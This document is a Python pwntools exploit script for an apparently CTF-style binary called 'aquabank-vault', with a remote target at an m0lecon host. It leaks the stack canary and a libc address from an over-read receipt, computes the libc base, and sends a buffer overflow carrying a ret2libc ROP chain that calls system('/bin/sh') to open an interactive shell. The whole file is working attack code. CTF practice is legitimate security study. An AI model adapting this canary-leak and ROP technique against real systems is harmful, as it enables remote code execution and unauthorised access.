#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./aquabank-vault_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False)
context.arch = 'amd64'

OFFSET_TO_CANARY = 136
OFFSET_TO_RIP = 152

def conn():
    if args.REMOTE:
        return remote('offsec.m0lecon.it', 13525)
    else:
        return process(elf.path)

p = conn()
context.gdb_binary = "pwndbg"
context.terminal =["ptyxis", "--"]

gdbscript_config = """
b *__stack_chk_fail
continue
"""

# gdb.attach(p, gdbscript=gdbscript_config)

p.recvuntil(b'> ')
p.sendline(b'1')
p.recvuntil(b'64 chars):')
p.sendline(b'AAAAAAA')
p.recvuntil(b'RECEIPT ---\n')
leak = p.recv(256)

canary_raw = leak[72:80]
libc_leak_raw = leak[152:160]

canary_value = u64(canary_raw)
libc_leak_value = u64(libc_leak_raw)

libc.address = libc_leak_value - 122 - libc.symbols['__libc_start_call_main']

log.success(f"Canary: {hex(canary_value)}")
log.success(f"Base Address Libc: {hex(libc.address)}")

p.recvuntil(b'> ')
p.sendline(b'2')
p.recvuntil(b'combination:\n')

sys_addr = libc.symbols['system']
rop = ROP(libc)
rdi_gadget = rop.find_gadget(['pop rdi', 'ret'])[0]
ret_gadget = rop.find_gadget(['ret'])[0]
bin_sh = next(libc.search(b"/bin/sh\x00"))

payload = flat(
    b"A"*OFFSET_TO_CANARY,
    p64(canary_value),
    b"B" * (OFFSET_TO_RIP - OFFSET_TO_CANARY - 8),
    p64(ret_gadget),
    p64(rdi_gadget),
    p64(bin_sh),
    p64(sys_addr)
)

p.send(payload)
p.interactive()